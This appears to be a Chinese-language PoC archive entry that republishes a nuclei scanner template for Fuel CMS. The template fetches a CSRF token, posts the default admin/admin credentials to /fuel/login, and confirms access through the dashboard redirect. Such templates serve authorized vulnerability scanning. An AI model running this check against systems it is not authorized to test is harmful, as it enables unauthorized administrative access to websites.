---
title: 'fuelcms-default-login: Fuel CMS - Default Admin Discovery'
cve: ''
severity: 高危
type: ''
vendor: thedaylightstudio
product: Fuel CMS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/fuelcms/fuelcms-default-login.yaml
biupoc_url: https://poc.biu.life/ti/biRgNzqXn2b9KSXkZDa_NbeYeZy90tvggUQvu-8aClVVC1xgdx5OcWxmmQNIGkme3DiXjEj-ahgzyHHLbD7egTIOdoEoU5RqXyqh
references:
- https://s4e.io/tools/fuel-cms-default-login-scanner
- https://forum.getfuelcms.com/discussion/1522/default-user-name-and-password
- https://medium.com/@0xH1S/ignite-writeup-tryhackme-1b376f0418e8
- https://notesbynisha.com/blog/ignite-tryhackme-walkthrough
- https://www.misecurity.net/cyberseclabs-fuel-walkthrough/
- https://docs.getfuelcms.com/general/security
- https://rsypertjr.net/index.php
- https://github.com/daylightstudio/FUEL-CMS/issues/308
- https://umar0x01.sh/post/ignite-thm/
- https://www.exploit-db.com/exploits/50477
---

# fuelcms-default-login: Fuel CMS - Default Admin Discovery

> 数据来源：[BiuPoC](https://poc.biu.life/ti/biRgNzqXn2b9KSXkZDa_NbeYeZy90tvggUQvu-8aClVVC1xgdx5OcWxmmQNIGkme3DiXjEj-ahgzyHHLbD7egTIOdoEoU5RqXyqh) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Fuel CMS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Fuel CMS default admin credentials were discovered.

## PoC

```yaml
id: fuelcms-default-login

info:
  name: Fuel CMS - Default Admin Discovery
  author: Adam Crosser
  severity: high
  description: Fuel CMS default admin credentials were discovered.
  reference:
    - https://docs.getfuelcms.com/general/security
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
  metadata:
    max-request: 2
  tags: fuelcms,default-login,oss,vuln

http:
  - raw:
      - |
        GET /fuel/login HTTP/1.1
        Host: {{Hostname}}
      - |
        POST /fuel/login HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        user_name={{username}}&password={{password}}&Login=Login&forward=&ci_csrf_token_FUEL={{csrftoken}}

    attack: pitchfork
    payloads:
      username:
        - admin
      password:
        - admin

    matchers-condition: and
    matchers:
      - type: word
        part: header
        words:
          - "/fuel/dashboard"

      - type: regex
        part: header
        regex:
          - 'fuel_(.*)='

      - type: status
        status:
          - 302

    extractors:
      - type: regex
        part: body
        name: csrftoken
        internal: true
        group: 1
        regex:
          - 'id="ci_csrf_token_FUEL" value="([0-9a-z]+)" \/>'
# digest: 4b0a00483046022100cfe3bd4fd3774f989a40bb9426310b400c9190367046602ddac4a555b63fd22d022100b2b705285876915a3921efb635f38fc91a0c7682698ee184426f26159481d8ce:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_fuelcms-default-login-fuel-cms-default-admin-discovery.yaml`](../../pocs/2025/2025_fuelcms-default-login-fuel-cms-default-admin-discovery.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/fuelcms/fuelcms-default-login.yaml
- https://s4e.io/tools/fuel-cms-default-login-scanner
- https://forum.getfuelcms.com/discussion/1522/default-user-name-and-password
- https://medium.com/@0xH1S/ignite-writeup-tryhackme-1b376f0418e8
- https://notesbynisha.com/blog/ignite-tryhackme-walkthrough
- https://www.misecurity.net/cyberseclabs-fuel-walkthrough/
- https://docs.getfuelcms.com/general/security
- https://rsypertjr.net/index.php
- https://github.com/daylightstudio/FUEL-CMS/issues/308
- https://umar0x01.sh/post/ignite-thm/
- https://www.exploit-db.com/exploits/50477
